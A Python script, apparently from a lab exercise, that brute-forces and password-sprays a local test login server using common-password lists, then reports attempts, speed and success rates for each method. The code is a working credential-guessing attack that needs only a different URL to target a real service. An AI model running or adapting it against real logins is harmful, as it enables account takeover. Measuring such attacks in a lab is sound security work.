import requests
import json
import os
import time

# 1. --- Configuration ---
SERVER_URL = "http://127.0.0.1:5000"
LOGIN_ENDPOINT = f"{SERVER_URL}/login"
DATASET_FILE = "users_dataset.json"
PASSWORD_BRUTE_FORCE_FILE = "top_10k_password"
PASSWORD_SPRAY_FILE = "top_100_password"
SLEEP_BETWEEN_ATTEMPTS = 0.0009 #needed so server doesn't disconnect from too high amount of requests
TEST_USERS = {}

# --- 2. UTILITY FUNCTIONS ---

def load_users():
    global TEST_USERS
    try:
        if not os.path.exists(DATASET_FILE):
            raise FileNotFoundError(f"Dataset file '{DATASET_FILE}' not found. Run 'test_users.py' first.")

        with open(DATASET_FILE, 'r') as f:
            user_list = json.load(f)
            TEST_USERS = {user['username']: user for user in user_list}
    except Exception as e:
        print(f"FATAL: Error loading user data: {e}")
        exit(1)


def attempt_login(username, password):
    payload = {"username": username, "password": password}
    try:
        response = requests.post(LOGIN_ENDPOINT, json=payload, timeout=10)
        return response.status_code == 200, response.status_code
    except requests.exceptions.ConnectionError:
        print("\nCONNECTION ERROR: Server is not running or unreachable. Exiting.")
        exit(1)
    except requests.exceptions.RequestException as e:
        return False, str(e)


# --- 3. ATTACK MODES ---

def password_spraying():
    cracked_users = {}
    attempts_count = 0

    try:
        with open(PASSWORD_SPRAY_FILE, 'r') as f:
            passwords_list = [line.strip() for line in f if line.strip()]

        for common_pass in passwords_list:
            for username, user_data in TEST_USERS.items():

                if username in cracked_users:
                    continue

                attempts_count += 1

                success, status_code = attempt_login(username, common_pass)
                time.sleep(SLEEP_BETWEEN_ATTEMPTS)

                if success:
                    cracked_users[username] = {
                        "password": common_pass,
                        "category": user_data['category'],
                    }
                    print(f"SPRAYED USER: {username} ({user_data['category']}) with password: {common_pass}")

    except FileNotFoundError:
        print(f"FATAL: Password list file '{PASSWORD_SPRAY_FILE}' not found. Please ensure it's in the directory.")
    except Exception as e:
        print(f"FATAL ERROR: {e}")
        return cracked_users, attempts_count

    return cracked_users, attempts_count

def brute_force():
    cracked_users = {}
    attempts_count = 0

    try:
        with open(PASSWORD_BRUTE_FORCE_FILE, 'r') as f:
            passwords_list = [line.strip() for line in f if line.strip()]

        for username, user_data in TEST_USERS.items():
            if username in cracked_users:
                continue
            print(f"Attempting to hack username: {username}.")

            for password_candidate in passwords_list:
                attempts_count += 1

                success, status_code = attempt_login(username, password_candidate)
                time.sleep(SLEEP_BETWEEN_ATTEMPTS)

                if success:
                    cracked_users[username] = {
                        "password": password_candidate,
                        "category": user_data['category'],
                    }
                    print(f"BRUTE FORCED USER: {username} ({user_data['category']}) with password: {password_candidate}")
                    break

    except FileNotFoundError:
        print(f"FATAL: Password list file '{PASSWORD_BRUTE_FORCE_FILE}' not found. Please ensure it's in the directory.")
    except Exception as e:
        print(f"FATAL ERROR: {e}")
        return cracked_users, attempts_count

    return cracked_users, attempts_count

# --- 4. MAIN EXECUTION ---

if __name__ == "__main__":

    load_users()

    start_time = time.perf_counter()
    bf_cracked_users, bf_attempts = brute_force()
    end_time = time.perf_counter()

    bf_time = end_time - start_time

    start_time = time.perf_counter()
    spray_cracked_users, spray_attempts = password_spraying()
    end_time = time.perf_counter()

    spraying_time = end_time - start_time

    bf_test_per_second = bf_attempts / bf_time
    spraying_test_per_second = spray_attempts / spraying_time

    bf_success_rate = (len(bf_cracked_users) / 30) * 100
    spraying_success_rate = (len(spray_cracked_users) / 30) * 100

    print("\n\n\n")
    print("\n\n\n")
    print(f"Successful spray cracked users: {spray_cracked_users}. \nTotal attempts: {spray_attempts}.\nTest Per Second: {spraying_test_per_second:.2f}. \nTime: {spraying_time:.2f}. \nSuccess rate: {spraying_success_rate:.2f}%.")
    print("\n\n\n")
    print(f"\nSuccessful brute force cracked users: {bf_cracked_users}. \nTotal attempts: {bf_attempts}. \nTest Per Second: {bf_test_per_second:.2f}. \nTime: {bf_time:.2f}. \nSuccess rate: {bf_success_rate:.2f}%.")
    print("\n\n\n")
    print("\n\n\n")

